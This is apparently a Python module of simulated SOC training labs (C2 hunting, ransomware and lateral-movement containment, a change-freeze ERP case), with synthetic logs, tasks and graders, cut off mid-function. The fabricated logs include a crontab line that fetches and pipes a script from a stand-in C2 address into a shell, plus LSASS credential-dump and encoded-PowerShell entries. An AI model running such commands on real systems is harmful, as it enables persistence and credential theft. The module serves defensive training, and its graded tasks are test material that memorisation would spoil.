"""SOC labs, family 2: hunting, scoping and containment. IOC hunts across sources, playbooks aimed at the right host,
containing the SOURCE not the victim, multi-vector response, lateral movement, containment that must not break a
critical service, and a case that is complete enough to close."""

from __future__ import annotations

from . import soc_casework as cw
from .soc_labs import (
    T, account, alert, all_of, asset, blocked_domains, blocked_ips, build, case_notes, credentials_reset, disabled, disposed,
    escalated, found, incident_for, isolated, keep_accounts, keep_domains, keep_hosts, keep_ips, last_seq, log, no_incident_for,
    no_outage, noise, register, scope_is, seq_of, service,
)

C2_IP, C2_DOM = "203.0.113.55", "evil-c2.example"


def _scoped_before_contain(hosts):
    def p(state: dict):
        scope = seq_of(state, "case_scope")
        if not scope:
            return False, "record the case scope (affected hosts, accounts, indicators) before you contain"
        for h in hosts:
            iso = cw.entries(state, "isolate_host", target=h)
            if iso and iso[0]["seq"] < scope:
                return False, f"{h} was isolated before the scope was recorded: scope first, then contain, so nothing is missed"
        return True, ""
    return p


# ═══ soc-threat-hunt-attacker-ip ═════════════════════════════════════════════

_HUNT_HOSTS = {"ws-finance-07", "ws-hr-03", "ws-eng-12"}


def _setup_hunt(state: dict) -> None:
    assets = [
        asset("ws-finance-07", "10.0.5.42", "finance workstation", criticality="high", data="restricted"),
        asset("ws-hr-03", "10.0.5.31", "HR workstation", criticality="normal", data="restricted"),
        asset("ws-eng-12", "10.0.6.12", "engineering workstation", criticality="normal"),
        asset("ws-legal-02", "10.0.5.60", "legal workstation (document management client)", criticality="normal"),
        asset("web01", "10.0.0.11", "public web server", criticality="critical"),
        asset("db01", "10.0.0.12", "customer database", criticality="critical", data="restricted"),
    ]
    logs = noise("soc-threat-hunt-attacker-ip", [a["name"] for a in assets], 40)
    for i in range(1, 4):
        logs.append(log(f"L-H{i:02d}", T(10, 1 + i, 15), "Firewall", "ws-finance-07", f"Outbound TCP 443 to {C2_IP} (known C2)", src_ip="10.0.5.42",
                        dst_ip=C2_IP, dst_port="443", event="allow"))
    logs += [
        log("L-H04", T(10, 1, 50), "DNS", "ws-finance-07", f"query {C2_DOM} A -> {C2_IP}", domain=C2_DOM, event="dns"),
        log("L-H05", T(11, 20, 3), "DNS", "ws-hr-03", f"query {C2_DOM} A -> 203.0.113.77 (the C2 moved to a new address)", domain=C2_DOM, event="dns"),
        log("L-H06", T(11, 20, 9), "Proxy", "ws-hr-03", f"GET https://{C2_DOM}/ping 200", domain=C2_DOM, dst_ip="203.0.113.77", event="web"),
        log("L-H07", T(12, 5, 41), "EDR", "ws-eng-12", r"file created C:\Users\dev\AppData\upd.exe sha256=a1b2c3d4e5f67890 (matches threat-intel hash)", event="file",
            sha256="a1b2c3d4e5f67890", process="upd.exe"),
        log("L-H08", T(12, 5, 44), "EDR", "ws-eng-12", "process upd.exe started by explorer.exe (no network activity yet)", event="process",
            sha256="a1b2c3d4e5f67890", process="upd.exe"),
        log("L-D01", T(9, 15, 0), "DNS", "ws-legal-02", "query evil-c2.example.net A -> 198.18.4.4 (marketing site, category Business)",
            domain="evil-c2.example.net", event="dns"),
        log("L-D02", T(9, 30, 0), "Firewall", "web01", "deny TCP 22 from 203.0.113.99 to 10.0.0.11 (scanner, not in threat intel)", src_ip="203.0.113.99",
            dst_ip="10.0.0.11", dst_port="22", event="deny"),
    ]
    build(state, assets=assets, logs=logs, accounts=[account("a.chen"), account("hr.clerk"), account("dev.lee")],
          services=[service("customer-db", "Customer database", "critical", hosts=["db01"]),
                    service("storefront", "Customer storefront", "critical", hosts=["web01"]),
                    service("legal-dms", "Legal document management", "medium", hosts=["ws-legal-02"])],
          iocs=[{"type": "ip", "value": C2_IP, "threat": "C2", "confidence": "high"},
                {"type": "domain", "value": C2_DOM, "threat": "C2", "confidence": "high"},
                {"type": "hash", "value": "a1b2c3d4e5f67890", "threat": "malware", "confidence": "high"}],
          alerts=[alert("AL-1003", "Outbound connection to known C2 domain", "critical", "ws-finance-07", C2_IP)],
          goal=("Hunt the C2 across every source", "A threat-intel report lists an IP, a domain and a file hash for one campaign. One alert fired. "
                "Find every host that touches ANY of the indicators, scope the case, then contain exactly those hosts."))


register(
    "soc-threat-hunt-attacker-ip",
    title="SOC Tier-2: Hunt a C2 Campaign Across DNS, Firewall and EDR",
    ticket="One alert, but the threat-intel report lists three indicators (IP, domain, file hash). Hunt each across the log sources, work out which hosts are really "
           "affected (one will not show up if you only search the IP, and one lookalike domain is not in the report), scope the case, then contain.",
    setup=_setup_hunt,
    tasks=[
        ("hunt", "Find at least one hit for each indicator type: the IP in firewall logs, the domain in DNS/proxy, and the hash in EDR",
         "Search each indicator in the source that records it. The IOC list is on the Threat Intel page. Use field filters (domain=...) for an exact match.",
         found(["L-H01", "L-H05", "L-H07"], "a hit on the IP, one on the domain from a host with no firewall hit, and one on the hash")),
        ("scope", "Open a case for AL-1003 and record the exact affected hosts and the three indicators as its scope",
         "Affected means it touched an exact indicator. A lookalike domain or an adjacent IP is not an indicator.",
         scope_is(lambda c: "AL-1003" in c.get("alert_ids", []), _HUNT_HOSTS, iocs=[C2_IP, C2_DOM, "a1b2c3d4e5f67890"])),
        ("contain", "After scoping, isolate every affected host and block the C2 address and domain",
         "Isolate the three hosts in your scope; block the IP and the exact domain, not the lookalike.",
         all_of(isolated(*_HUNT_HOSTS), blocked_ips(C2_IP), blocked_domains(C2_DOM), _scoped_before_contain(_HUNT_HOSTS))),
        ("handoff", "Dispose AL-1003 as a true positive and escalate it with the right severity and owner",
         "Confirmed C2 on a host holding restricted data is critical; a compromised host belongs to Incident Response.",
         all_of(disposed("AL-1003", "true_positive", {"malware_c2"}, {"L-H01", "L-H02", "L-H03", "L-H04"}), escalated("AL-1003", {"critical"}, "ir-tier2"))),
    ],
    constraints=[keep_hosts("ws-legal-02", "web01", "db01"), keep_domains("evil-c2.example.net"), keep_ips("203.0.113.99"), no_outage(("critical", "high"))],
    limitations=["Threat intel is a static list in this model; real indicators age out and need confidence scoring before they are blocked."],
)


# ═══ soc-execute-containment-playbook ════════════════════════════════════════

def _setup_playbook(state: dict) -> None:
    assets = [asset("ws-legal-02", "10.0.5.60", "legal workstation", criticality="normal", data="restricted"),
              asset("ws-hr-03", "10.0.5.31", "HR workstation", criticality="normal", data="restricted"),
              asset("fs01", "10.0.0.20", "file server", criticality="critical", data="restricted"),
              asset("dc01", "10.0.0.5", "domain controller", criticality="critical", owner="identity-team", data="restricted")]
    logs = noise("soc-execute-containment-playbook", [a["name"] for a in assets], 30)
    logs += [
        log("L-P01", T(13, 1, 9), "EDR", "ws-legal-02", "unsigned svc_update.exe opened a handle to lsass.exe with PROCESS_VM_READ (credential-dumping pattern)",
            event="process", process="svc_update.exe", user="l.moreau"),
        log("L-P02", T(13, 2, 0), "EDR", "ws-legal-02", f"svc_update.exe established TLS to {C2_IP}:443, repeating every 60s", event="network", process="svc_update.exe",
            dst_ip=C2_IP),
        log("L-P03", T(13, 2, 1), "Firewall", "ws-legal-02", f"Outbound TCP 443 to {C2_IP} (known C2)", src_ip="10.0.5.60", dst_ip=C2_IP, event="allow"),
        log("L-Q01", T(13, 10, 0), "EDR", "ws-hr-03", r"AV: EICAR-Test-File detected in C:\Users\hr\Downloads\eicar.com, quarantined", event="av", process="eicar.com"),
        log("L-Q02", T(8, 0, 0), "ChangeCal", "ws-hr-03", "SAT-2026-10 APPROVED: security-awareness campaign delivers EICAR test files to the HR department on 26 Oct (owner: awareness team)",
            event="change", ticket="SAT-2026-10"),
    ]
    build(state, assets=assets, logs=logs, accounts=[account("l.moreau", "paralegal"), account("hr.clerk")],
          services=[service("file-services", "File services", "critical", hosts=["fs01"]),
                    service("directory", "Directory services", "critical", hosts=["dc01"])],
          alerts=[alert("AL-3001", "Credential dumping: LSASS access by unsigned binary", "critical", "ws-legal-02", C2_IP),
                  alert("AL-3002", "Malware detected: EICAR test file", "high", "ws-hr-03", "")],
          goal=("Run the right playbook on the right host", "Two malware alerts, two hosts. Only one is real. Run Malware Containment on the host the evidence "
                "implicates, and handle the other correctly."))


register(
    "soc-execute-containment-playbook",
    title="SOC Tier-2: Run Malware Containment on the Right Host",
    ticket="Two 'malware' alerts fired on two workstations in the same hour. A playbook isolates a host and collects forensics, so it must be aimed at the right one. "
           "Triage both, run Malware Containment on the real infection, reset what the attacker could have stolen, and close both alerts correctly.",
    setup=_setup_playbook,
    tasks=[
        ("evidence", "Retrieve the endpoint evidence for ws-legal-02 and the explanation for the EICAR detection on ws-hr-03",
         "Search EDR for each host. Then check whether a change record explains the detection.",
         found(["L-P01", "L-P03", "L-Q01", "L-Q02"], "the LSASS access, the beaconing, the EICAR detection and its change record")),
        ("judge", "Dispose AL-3001 as a true positive and AL-3002 as a benign true positive, each citing the decisive log line",
         "A real detection of a harmless planned test is a benign true positive, not a false positive.",
         all_of(disposed("AL-3001", "true_positive", {"credential_theft", "malware_c2"}, {"L-P01", "L-P02", "L-P03"}),
                disposed("AL-3002", "benign_true_positive", {"none"}, {"L-Q02"}))),
        ("playbook", "Run the Malware Containment playbook against ws-legal-02 and reset the credentials the dump exposed (l.moreau)",
         "Pick the playbook, then give it a target host. LSASS holds the credentials of whoever is logged on.",
         lambda s: (any(r["playbook_id"] == "pb-malware-contain" and r["target"] == "ws-legal-02" for r in s.get("playbook_runs", []))
                    and any(f["host"] == "ws-legal-02" for f in s.get("forensics", []))
                    and (s.get("accounts") and next(a for a in s["accounts"] if a["user"] == "l.moreau").get("must_change_password")),
                    "run pb-malware-contain against ws-legal-02 (isolates it and collects forensics) and reset l.moreau's credentials")),
        ("close", "Close AL-3001 as contained after the playbook and AL-3002 as benign",
         "Resolutions follow dispositions: contained for the real infection, benign for the planned test.",
         lambda s: all_of(
             lambda st: ((st.get("alerts") and next(a for a in st["alerts"] if a["id"] == "AL-3001").get("closure", {}).get("resolution") == "contained"
                          and next(a for a in st["alerts"] if a["id"] == "AL-3001")["closure"]["seq"] > seq_of(st, "playbook")),
                         "close AL-3001 as contained after the playbook has run"),
             lambda st: ((next(a for a in st["alerts"] if a["id"] == "AL-3002").get("closure", {}).get("resolution") == "benign"),
                         "close AL-3002 as benign"))(s)),
    ],
    constraints=[keep_hosts("ws-hr-03", "fs01", "dc01"), no_outage(), no_incident_for("AL-3002")],
    limitations=["The playbook models two steps (isolate, collect forensics); it does not remove malware artifacts, which a real playbook would hand to a remediation tool."],
)


# ═══ soc-ransomware-quarantine ═══════════════════════════════════════════════

_RSRC = {"L-R01", "L-R02", "L-R03"}
_REDR = {"L-R04", "L-R05", "L-R06"}


def _setup_ransom(state: dict) -> None:
    assets = [asset("fs01", "10.0.0.20", "department file server (payroll and finance shares)", criticality="critical", data="restricted"),
              asset("ws-hr-03", "10.0.5.31", "HR workstation", criticality="normal", data="restricted"),
              asset("db01", "10.0.0.12", "customer database", criticality="critical", data="restricted"),
              asset("dc01", "10.0.0.5", "domain controller", criticality="critical", owner="identity-team", data="restricted")]
    logs = noise("soc-ransomware-quarantine", [a["name"] for a in assets], 30)
    logs += [
        log("L-R01", T(14, 2, 10), "FileAudit", "fs01", r"SMB: 4,812 files under \\fs01\payroll renamed to *.locked within 90s by hr.clerk from 10.0.5.31",
            user="hr.clerk", src_ip="10.0.5.31", event="rename"),
        log("L-R02", T(14, 2, 40), "FileAudit", "fs01", r"SMB: README_DECRYPT.txt created in 212 folders by hr.clerk from 10.0.5.31", user="hr.clerk", src_ip="10.0.5.31", event="create"),
        log("L-R03", T(14, 3, 20), "FileAudit", "fs01", r"SMB: shadow-copy deletion requested by hr.clerk from 10.0.5.31 (denied)", user="hr.clerk", src_ip="10.0.5.31", event="vss"),
        log("L-R04", T(13, 58, 2), "EDR", "ws-hr-03", "crypt0.exe launched by outlook.exe (attachment invoice_scan.exe)", event="process", process="crypt0.exe", parent="outlook.exe", user="hr.clerk"),
        log("L-R05", T(14, 1, 30), "EDR", "ws-hr-03", r"crypt0.exe enumerating network shares \\fs01\*", event="network", process="crypt0.exe"),
        log("L-R06", T(14, 4, 0), "EDR", "ws-hr-03", "ransom note README_DECRYPT.txt written to the local desktop", event="file", process="crypt0.exe"),
        log("L-R07", T(14, 5, 0), "EDR", "fs01", "no suspicious process on fs01; file changes originate from remote SMB sessions", event="health"),
        log("L-R08", T(8, 1, 0, day=25), "WinSec", "fs01", "4624 logon type 3 user=hr.clerk from 10.0.5.31 (normal daily mount, yesterday)", event="4624", user="hr.clerk", src_ip="10.0.5.31"),
    ]
    build(state, assets=assets, logs=logs, accounts=[account("hr.clerk", "HR clerk"), account("svc-backup", "backup service", service=True)],
          services=[service("file-services", "File services", "critical", hosts=["fs01"]), service("payroll", "Payroll processing", "critical", hosts=["fs01"]),
                    service("backups", "Nightly backups", "high", accounts=["svc-backup"])],
          alerts=[alert("AL-5001", "Mass file modification: .locked renames on fs01", "critical", "fs01", "10.0.5.31")],
          goal=("Ransomware is encrypting the file server", "fs01 shows thousands of renamed files. Find where the encryption is really running, stop it at the source, "
                "and keep the shared file service you are protecting online."))


register(
    "soc-ransomware-quarantine",
    title="SOC Tier-2: Ransomware on the File Server - Contain the Source, Not the Victim",
    ticket="AL-5001 says fs01 is being encrypted. fs01 is critical and payroll runs on it. Find the machine that is actually running the encryptor, cut it and "
           "its account off, escalate, and do not take the file server offline.",
    setup=_setup_ransom,
    tasks=[
        ("source", "Retrieve the file-audit lines that show where the renames come from and the EDR lines on that machine",
         "FileAudit rows on fs01 carry the source IP of each SMB session; then look at EDR for the machine behind that IP.",
         found(["L-R01", "L-R04", "L-R07"], "the SMB source, the encryptor process and the clean EDR verdict on fs01")),
        ("judge", "Dispose AL-5001 as a true positive ransomware, citing the SMB source AND the encryptor process",
         "Two independent sources: the file audit on fs01 and the EDR on the source host.",
         disposed("AL-5001", "true_positive", {"ransomware"}, _RSRC | _REDR, corroborate=[_RSRC, _REDR])),
        ("contain", "Isolate the source workstation and take its account out of play",
         "The alert's asset is the victim. Isolate the host the encryption is launched from and disable or reset the account the SMB session used.",
         all_of(isolated("ws-hr-03"), credentials_reset("hr.clerk", or_disabled=True))),
        ("handoff", "Escalate AL-5001 with the right severity and owner",
         "Confirmed ransomware on a host with restricted data and a critical file service is critical; a compromised host belongs to Incident Response.",
         all_of(disposed("AL-5001", "true_positive", {"ransomware"}, _RSRC | _REDR), isolated("ws-hr-03"), escalated("AL-5001", {"critical"}, "ir-tier2"))),
    ],
    constraints=[keep_hosts("fs01", "db01", "dc01"), keep_accounts("svc-backup"), no_outage()],
    limitations=["Encryption does not progress in this model, so isolating late has no extra damage; in real ransomware every minute widens the blast radius."],
)


# ═══ soc-red-vs-blue-dual-containment ════════════════════════════════════════

_VA = {f"L-V{i:02d}" for i in range(1, 41)}


def _setup_dual(state: dict) -> None:
    assets = [asset("web01", "10.0.0.11", "public web server: storefront, isolation needs an approved change during trading", criticality="high",
                    isolation="approval_required"),
              asset("ws-finance-07", "10.0.5.42", "finance workstation", criticality="high", data="restricted"),
              asset("db01", "10.0.0.12", "customer database", criticality="critical", data="restricted"),
              asset("dc01", "10.0.0.5", "domain controller", criticality="critical", owner="identity-team", data="restricted")]
    logs = noise("soc-red-vs-blue-dual-containment", [a["name"] for a in assets], 30)
    for i in range(1, 41):
        user = "root" if i % 2 else "deploy"
        logs.append(log(f"L-V{i:02d}", T(9, 50, i), "sshd", "web01", f"Failed password for {user} from 198.51.100.23", user=user, src_ip="198.51.100.23", outcome="failure", event="ssh_login"))
    logs += [
        log("L-V41", T(9, 51, 5), "sshd", "web01", "Accepted password for deploy from 198.51.100.23 (this attacker had 40 failures first)", user="deploy", src_ip="198.51.100.23",
            outcome="success", event="ssh_login"),
        log("L-V42", T(9, 52, 30), "EDR", "web01", f"crontab modified for deploy: */5 * * * * curl http://{C2_IP}/s.sh | sh", event="persistence", user="deploy"),
        log("L-V43", T(9, 55, 0), "Firewall", "web01", f"Outbound TCP 80 to {C2_IP} (known C2)", src_ip="10.0.0.11", dst_ip=C2_IP, event="allow"),
        log("L-W01", T(10, 2, 11), "EDR", "ws-finance-07", "powershell.exe -enc <base64> spawned by winword.exe", event="process", process="powershell.exe", parent="winword.exe", user="a.chen"),
        log("L-W02", T(10, 2, 15), "Firewall", "ws-finance-07", f"Outbound TCP 443 to {C2_IP} (known C2)", src_ip="10.0.5.42", dst_ip=C2_IP, event="allow"),
    ]
    build(state, assets=assets, logs=logs, accounts=[account("deploy", "CI deploy account (SSH key and password)", service=True), account("a.chen", "finance analyst")],
          services=[service("storefront", "Customer storefront", "critical", hosts=["web01"]),
                    service("release-pipeline", "Release pipeline", "medium", accounts=["deploy"]),
                    service("customer-db", "Customer database", "critical", hosts=["db01"])],
          iocs=[{"type": "ip", "value": C2_IP, "threat": "C2", "confidence": "high"}],
          alerts=[alert("AL-1002", "Multiple failed SSH logins", "medium", "web01", "198.51.100.23"),
                  alert("AL-1003", "Outbound connection to known C2 domain", "critical", "ws-finance-07", C2_IP)],
          goal=("Two footholds at once", "The attacker used an SSH brute force that SUCCEEDED on web01 and a phishing foothold on ws-finance-07. Contain both vectors "
                "without taking the storefront down or breaking the release pipeline."))


register(
    "soc-red-vs-blue-dual-containment",
    title="SOC Tier-2: Two Footholds, Two Containments (Without Breaking Production)",
    ticket="One attacker, two ways in. AL-1002 looks like routine SSH noise but the log shows the guessing worked, and AL-1003 is a phishing foothold on a finance machine. "
           "Contain each vector with the action that fits it, keep the storefront up, and hand both to Incident Response.",
    setup=_setup_dual,
    tasks=[
        ("evidence", "Retrieve the successful SSH login, the cron persistence and the finance host's PowerShell and beacon",
         "Search sshd for 'Accepted' on web01, EDR for web01 persistence, and the finance workstation's EDR and firewall rows.",
         found(["L-V41", "L-V42", "L-W01", "L-W02"], "the accepted login, the persistence and the phishing foothold")),
        ("judge", "Dispose AL-1002 as a brute force that succeeded and AL-1003 as C2, each citing the decisive lines",
         "The AL-1002 call must cite the ACCEPTED login: without it you have only noise.",
         all_of(disposed("AL-1002", "true_positive", {"brute_force"}, {"L-V41"}), disposed("AL-1003", "true_positive", {"malware_c2"}, {"L-W01", "L-W02"}))),
        ("vector-ssh", "Contain the SSH vector: block the attacker, and reset (do not disable) the deploy account",
         "The deploy account feeds the release pipeline: reset its credentials and revoke sessions instead of disabling it.",
         all_of(blocked_ips("198.51.100.23"), credentials_reset("deploy"))),
        ("vector-phish", "Contain the phishing vector: isolate ws-finance-07, block the C2, and escalate both alerts as critical to Incident Response",
         "web01 stays up (isolation needs an approved change); Incident Response decides on it. Escalate AL-1002 and AL-1003.",
         all_of(isolated("ws-finance-07"), blocked_ips(C2_IP), escalated("AL-1002", {"critical"}, "ir-tier2"), escalated("AL-1003", {"critical"}, "ir-tier2"))),
    ],
    constraints=[keep_hosts("web01", "db01", "dc01"), keep_accounts("deploy"), no_outage()],
    limitations=["Persistence on web01 (the cron entry) is evidence only: removing it is Incident Response's job and is not modelled."],
)


# ═══ soc-lateral-movement-psexec ═════════════════════════════════════════════

def _setup_lateral(state: dict) -> None:
    assets = [asset("ws-eng-12", "10.0.6.12", "engineering workstation", criticality="normal"),
              asset("app-build-02", "10.0.6.40", "CI build server", criticality="normal", owner="app-owners"),
              asset("jump01", "10.0.0.8", "admin jump host", criticality="high", owner="network-ops"),
              asset("db01", "10.0.0.12", "customer database", criticality="critical", data="restricted"),
              asset("dc01", "10.0.0.5", "domain controller", criticality="critical", owner="identity-team", data="restricted"),
              asset("fs01", "10.0.0.20", "file server", criticality="critical", data="restricted")]
    logs = noise("soc-lateral-movement-psexec", [a["name"] for a in assets], 36)
    logs += [
        log("L-M01", T(11, 2, 0), "EDR", "ws-eng-12", "rundll32.exe loaded comsvcs.dll MiniDump targeting lsass.exe (credential dump) as jdoe", event="process", process="rundll32.exe", user="jdoe"),
        log("L-M02", T(11, 5, 10), "WinSec", "app-build-02", "4624 logon type 3 user=jdoe src=ws-eng-12 (10.0.6.12), first time this account used this host", event="4624", user="jdoe", src_ip="10.0.6.12"),
        log("L-M03", T(11, 5, 14), "WinSec", "app-build-02", r"5145 \\app-build-02\ADMIN$ write PSEXESVC.exe by jdoe from 10.0.6.12", event="5145", user="jdoe", src_ip="10.0.6.12"),
        log("L-M04", T(11, 5, 16), "WinSec", "app-build-02", "7045 service installed: PSEXESVC (image ADMIN$\\PSEXESVC.exe) by jdoe", event="7045", user="jdoe", src_ip="10.0.6.12"),
        log("L-M05", T(11, 9, 3), "WinSec", "dc01", "4625 logon failed user=jdoe src=app-build-02 (account not permitted to log on to domain controllers)", event="4625", user="jdoe", src_ip="10.0.6.40", outcome="failure"),
        log("L-M06", T(11, 9, 20), "WinSec", "db01", "4625 logon failed user=jdoe src=app-build-02 (denied by database access policy)", event="4625", user="jdoe", src_ip="10.0.6.40", outcome="failure"),
        log("L-B01", T(3, 0, 5, day=22), "WinSec", "app-build-02", "7045 service installed: PSEXESVC by it.admin from jump01 (10.0.0.8)", event="7045", user="it.admin", src_ip="10.0.0.8"),
        log("L-B02", T(2, 0, 0, day=22), "ChangeCal", "app-build-02", "CHG-4390 APPROVED: monthly patch run using PsExec from jump01 to build servers, owner it-ops", event="change", ticket="CHG-4390"),
    ]
    build(state, assets=assets, logs=logs, accounts=[account("jdoe", "engineer"), account("it.admin", "IT administrator", privileged=True), account("svc-ci", "CI service", service=True)],
          services=[service("ci-builds", "CI builds", "medium", hosts=["app-build-02"]), service("admin-jump", "Admin jump host", "high", hosts=["jump01"]),
                    service("customer-db", "Customer database", "critical", hosts=["db01"]), service("directory", "Directory services", "critical", hosts=["dc01"]),
                    service("file-services", "File services", "critical", hosts=["fs01"])],
          alerts=[alert("AL-8001", "Admin share access followed by remote service install", "medium", "app-build-02", "10.0.6.12"),
                  alert("AL-8002", "PsExec service installed on a build server", "low", "app-build-02", "10.0.0.8")],
          goal=("Follow the lateral movement", "Two alerts on the build server. One is an attacker moving sideways with a stolen account, the other is routine admin work. Trace the chain, "
                "scope exactly the compromised hosts and account, then contain them without touching the domain controller or database."))


register(
    "soc-lateral-movement-psexec",
    title="SOC Tier-2: Trace Lateral Movement With PsExec Across the Network",
    ticket="A build server shows remote service installs. Work out who moved from where to where (and where they failed), separate it from last week's approved PsExec run, "
           "record the scope, contain exactly the compromised hosts and the stolen account, and escalate.",
    setup=_setup_lateral,
    tasks=[
        ("trace", "Retrieve the whole chain: the credential dump, the remote logon and service install, the failed attempts on dc01 and db01, and the approved admin run",
         "Search Windows security logs for jdoe across hosts, then for PSEXESVC. Note the source address of each logon.",
         found(["L-M01", "L-M04", "L-M05", "L-M06", "L-B01", "L-B02"], "every hop of the chain and the benign admin run")),
        ("judge", "Dispose AL-8001 as true-positive lateral movement and AL-8002 as a benign true positive, citing the decisive lines",
         "AL-8001 is proved by the ADMIN$ write and service install from a workstation; AL-8002 by the approved change record.",
         all_of(disposed("AL-8001", "true_positive", {"lateral_movement"}, {"L-M03", "L-M04"}), disposed("AL-8002", "benign_true_positive", {"none"}, {"L-B02"}))),
        ("scope", "Open a case for AL-8001 with the exact compromised hosts and account as its scope, and a timeline note citing the service install",
         "Compromised = origin and every host the stolen account ran code on. dc01 and db01 only saw FAILED attempts; jump01 is the approved admin.",
         all_of(scope_is(lambda c: "AL-8001" in c.get("alert_ids", []), {"ws-eng-12", "app-build-02"}, accounts={"jdoe"}),
                case_notes(1, evidence_any=[{"L-M04"}], alerts={"AL-8001"}))),
        ("contain", "After scoping, isolate both compromised hosts, disable jdoe and escalate AL-8001 with the right severity and owner",
         "Isolate ws-eng-12 and app-build-02 only. CI builds will pause; that is the accepted cost. Confirmed activity, credential theft, no domain compromise: high, Incident Response.",
         all_of(isolated("ws-eng-12", "app-build-02"), disabled("jdoe"), _scoped_before_contain(["ws-eng-12", "app-build-02"]), escalated("AL-8001", {"high"}, "ir-tier2"))),
    ],
    constraints=[keep_hosts("dc01", "db01", "jump01", "fs01"), keep_accounts("it.admin", "svc-ci"), no_outage(("critical", "high")), no_incident_for("AL-8002")],
    limitations=["Isolating app-build-02 pauses CI builds (a medium-criticality service); the model records that outage but only critical and high services fail the lab."],
)


# ═══ soc-contain-c2-critical-erp ═════════════════════════════════════════════

def _setup_erp(state: dict) -> None:
    assets = [asset("erp-app-02", "10.0.2.20", "ERP application server: finance close", criticality="critical", owner="app-owners", data="restricted",
                    isolation="approval_required"),
              asset("erp-db-01", "10.0.2.21", "ERP database", criticality="critical", owner="app-owners", data="restricted"),
              asset("ws-finance-07", "10.0.5.42", "finance workstation", criticality="high", data="restricted")]
    logs = noise("soc-contain-c2-critical-erp", [a["name"] for a in assets], 28)
    logs.append(log("L-C01", T(6, 41, 0), "EDR", "erp-app-02", r"scheduled task 'WinSvcHost' created by SYSTEM running C:\ProgramData\svchost32.exe (unsigned, rare)",
                    event="persistence", process="svchost32.exe"))
    for i in range(2, 8):
        logs.append(log(f"L-C{i:02d}", T(6, 42 + i, 0), "Firewall", "erp-app-02", f"Outbound TCP 443 to {C2_IP}, 900 bytes, interval 60s", src_ip="10.0.2.20", dst_ip=C2_IP,
                        dst_port="443", event="allow", bytes_out="900"))
    logs += [
        log("L-C08", T(6, 41, 20), "DNS", "erp-app-02", f"query {C2_DOM} A -> {C2_IP}", domain=C2_DOM, event="dns"),
        log("L-C09", T(7, 0, 0), "EDR", "erp-app-02", "svchost32.exe has read no files outside its own folder; no outbound transfer above 5 KB (no staging, no exfiltration yet)", event="health", process="svchost32.exe"),
        log("L-C10", T(8, 0, 0, day=20), "ChangeCal", "erp-app-02", "FREEZE 24-31 Oct: finance close. No downtime on erp-app-02 or erp-db-01 without a CAB-approved change.", event="change", ticket="FREEZE-FIN-Q3"),
    ]
    build(state, assets=assets, logs=logs, accounts=[account("svc-erp", "ERP application service account", service=True)],
          services=[service("erp-close", "ERP finance close", "critical", hosts=["erp-app-02"], accounts=["svc-erp"]),
                    service("erp-db", "ERP database", "critical", hosts=["erp-db-01"])],
          iocs=[{"type": "ip", "value": C2_IP, "threat": "C2", "confidence": "high"}, {"type": "domain", "value": C2_DOM, "threat": "C2", "confidence": "high"}],
          alerts=[alert("AL-9001", "C2 beacon from erp-app-02", "critical", "erp-app-02", C2_IP)],
          goal=("A C2 beacon on a server you may not switch off", "The ERP application server is beaconing to a known C2 during the finance-close freeze. Cut the attacker's channel "
                "at the network, keep the ERP running, and hand the host decision to Incident Response with the evidence."))


register(
    "soc-contain-c2-critical-erp",
    title="SOC Tier-2: C2 Beacon on the ERP Server During Finance Close",
    ticket="erp-app-02 is beaconing to a known C2. It is business-critical and a change freeze is in force: isolating it would stop finance close. Confirm the threat from the logs, "
           "contain it at the network layer instead, escalate with the evidence for the freeze, and leave the ERP running.",
    setup=_setup_erp,
    tasks=[
        ("evidence", "Retrieve the persistence, the beaconing, the evidence that nothing has been taken yet, and the freeze notice",
         "EDR on erp-app-02, firewall/DNS to the C2, and the change calendar for erp-app-02.",
         found(["L-C01", "L-C02", "L-C09", "L-C10"], "the dropped task, the beacons, the no-exfiltration verdict and the freeze")),
        ("judge", "Dispose AL-9001 as a true positive C2, citing the endpoint AND the network",
         "Persistence on the host plus periodic traffic to a known C2 is two independent sources.",
         disposed("AL-9001", "true_positive", {"malware_c2"}, {f"L-C{i:02d}" for i in range(2, 9)} | {"L-C01"},
                  corroborate=[{"L-C01", "L-C09"}, {f"L-C{i:02d}" for i in range(2, 9)}])),
        ("contain", "Contain at the network layer: block the C2 address and domain, without isolating erp-app-02 or disabling its service account",
         "Block egress to the C2 instead of cutting the host. The service-impact panel shows what depends on erp-app-02 and svc-erp.",
         all_of(blocked_ips(C2_IP), blocked_domains(C2_DOM))),
        ("handoff", "Escalate AL-9001 as critical to Incident Response and record a case note citing the freeze that stopped you isolating the host",
         "Open a case for AL-9001; the note must cite the freeze and the no-exfiltration lines so the next analyst can justify the decision.",
         all_of(escalated("AL-9001", {"critical"}, "ir-tier2"), case_notes(1, evidence_any=[{"L-C10"}, {"L-C09"}], alerts={"AL-9001"}))),
    ],
    constraints=[keep_hosts("erp-app-02", "erp-db-01"), keep_accounts("svc-erp"), no_outage()],
    limitations=["Blocking the C2 stops new beacons but a real attacker with an established foothold may have other channels; Incident Response still owns eradication."],
)


# ═══ soc-case-timeline-closure ═══════════════════════════════════════════════

_K_INIT, _K_C2, _K_VERIFY = {"L-K01"}, {"L-K02", "L-K03", "L-K04", "L-K05"}, {"L-K07", "L-K08", "L-K09"}


def _setup_closure(state: dict) -> None:
    assets = [asset("ws-finance-07", "10.0.5.42", "finance workstation", criticality="high", data="restricted"),
              asset("db01", "10.0.0.12", "customer database", criticality="critical", data="restricted"),
              asset("dc01", "10.0.0.5", "domain controller", criticality="critical", owner="identity-team", data="restricted")]
    logs = noise("soc-case-timeline-closure", [a["name"] for a in assets], 24, start_hour=13)
    logs.append(log("L-K01", T(14, 2, 11), "EDR", "ws-finance-07", "powershell.exe -enc <base64> spawned by winword.exe", event="process", process="powershell.exe", parent="winword.exe", user="a.chen"))
    for i in range(2, 5):
        logs.append(log(f"L-K0{i}", T(14, 2 + i, 15), "Firewall", "ws-finance-07", f"Outbound TCP 443 to {C2_IP} (known C2)", src_ip="10.0.5.42", dst_ip=C2_IP, event="allow"))
    logs += [
        log("L-K05", T(14, 2, 14), "DNS", "ws-finance-07", f"query {C2_DOM} A -> {C2_IP}", domain=C2_DOM, event="dns"),
        log("L-K06", T(14, 20, 0), "EDR", "ws-finance-07", "network isolation applied to ws-finance-07 by the SOC", event="containment"),
        log("L-K07", T(14, 21, 15), "Firewall", "ws-finance-07", f"deny TCP 443 from 10.0.5.42 to {C2_IP} (blocked by SOC rule)", src_ip="10.0.5.42", dst_ip=C2_IP, event="deny"),
        log("L-K08", T(14, 41, 15), "Firewall", "ws-finance-07", f"deny TCP 443 from 10.0.5.42 to {C2_IP} (blocked by SOC rule, host isolated)", src_ip="10.0.5.42", dst_ip=C2_IP, event="deny"),
